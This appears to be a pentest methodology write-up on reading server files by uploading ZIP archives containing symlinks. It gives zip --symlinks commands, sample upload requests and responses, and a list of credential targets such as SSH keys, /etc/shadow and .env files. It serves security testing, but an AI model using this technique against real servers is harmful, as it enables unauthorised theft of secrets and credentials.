# ZIP Symlink Local File Read via Archive Extraction

## Overview

File upload endpoints accepting ZIP archives that auto-extract contents may follow embedded symbolic links during extraction. If server resolves symlinks at read/serve time rather than stripping at extraction time, attacker reads arbitrary files from server filesystem. Extracted file contents returned base64-encoded or raw in response body.

## Indicators of Vulnerability

- Upload endpoint accepts ZIP files and silently extracts server-side
- Uploaded file contents reflected back in response (raw or base64-encoded)
- No validation strips or rejects symbolic links during ZIP extraction
- Server process has read access to sensitive files (e.g., `/etc/passwd`, `/proc/self/environ`)
- Response body changes when uploading different archive contents

## Exploitation Methodology

### Step 1: Create symbolic link pointing to target file

```bash
ln -s /etc/passwd link
```

### Step 2: Package symlink into ZIP archive, preserving symlink metadata

```bash
# --symlinks flag critical: without it, zip follows link and stores file content
# With --symlinks, zip stores the symlink itself (type 0xA in local file header)
zip --symlinks payload.zip link
```

### Step 3: Upload archive to target endpoint

```
POST /api/v1/uploads HTTP/1.1
Host: target.example.com
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file"; filename="payload.zip"
Content-Type: application/zip

<binary ZIP contents>
------Boundary--
```

### Step 4: Retrieve response containing symlink-resolved file contents

Server extracts archive, resolves symlink, returns contents of target file — typically base64-encoded.

### Expanding attack: directory enumeration via symlink to directory

```bash
ln -s /etc link_dir
zip --symlinks dir_enum.zip link_dir
```

### Common high-value targets for symlink destination

```bash
ln -s /etc/passwd link
ln -s /etc/shadow link          # requires root read access
ln -s /proc/self/environ link   # environment variables — may contain secrets
ln -s /proc/self/cmdline link   # process command line arguments
ln -s ~/.ssh/id_rsa link        # SSH private key of the service account
ln -s /app/config/database.yml link  # application database credentials (Rails)
ln -s /var/www/html/.env link   # Laravel/Node .env file with secrets
```

## Example Requests and Responses

### Upload request

```http
POST /api/v1/uploads HTTP/1.1
Host: target.example.com
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryABC123

------WebKitFormBoundaryABC123
Content-Disposition: form-data; name="resume"; filename="payload.zip"
Content-Type: application/zip

<ZIP binary with embedded symlink: link -> /etc/passwd>
------WebKitFormBoundaryABC123--
```

### Response containing base64-encoded file contents

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
  "status": "success",
  "filename": "link",
  "content": "cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaApkYWVtb246eDox..."
  // ^ base64-encoded /etc/passwd contents returned after symlink resolution
}
```

### Decode response

```bash
echo "cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaApkYWVtb246eDox..." | base64 -d
# Expected output: root:x:0:0:root:/root:/bin/bash
#                  daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
```

## Validation and Impact Demonstration

### CONFIRM

```bash
ln -s /etc/hostname canary
zip --symlinks canary_test.zip canary
# Upload canary_test.zip and decode the response
# If the hostname of the server appears in the response, symlink traversal is confirmed
```

### EXPLOIT

```bash
ln -s /etc/passwd etc_passwd
zip --symlinks lfi_passwd.zip etc_passwd
# Upload and decode; presence of root:x:0:0 confirms arbitrary file read
```

### POC — escalate to application secrets

```bash
ln -s /proc/self/environ proc_environ
zip --symlinks lfi_environ.zip proc_environ
# Upload and decode; any SECRET_KEY, DB_PASSWORD, AWS_SECRET_ACCESS_KEY in output
# constitutes a critical-severity finding beyond simple LFI
```

## Key Takeaways

- ZIP extraction libraries preserving UNIX symlink entries (type `0xA`) without sanitization write live symlink to disk; subsequent reads resolve link through OS, bypassing application-layer path checks.
- Where to look: any file upload accepting ZIP, tar, or archive formats where server reflects extracted content — document parsers, resume processors, avatar/asset uploaders, import features.
- `--symlinks` flag essential: standard `zip` without flag dereferences symlink at archive creation time, storing file content instead of link metadata.
- Severity: P2 — arbitrary local file read; escalates to P1 if read path yields credentials enabling authentication bypass, RCE, or pivoting.
- Same technique applies to `.tar.gz` archives (symlink preservation is default in many tar implementations) and nested archives.
- Defense: use libraries that explicitly skip or replace symlinks; validate no extracted entry resolves outside intended destination.
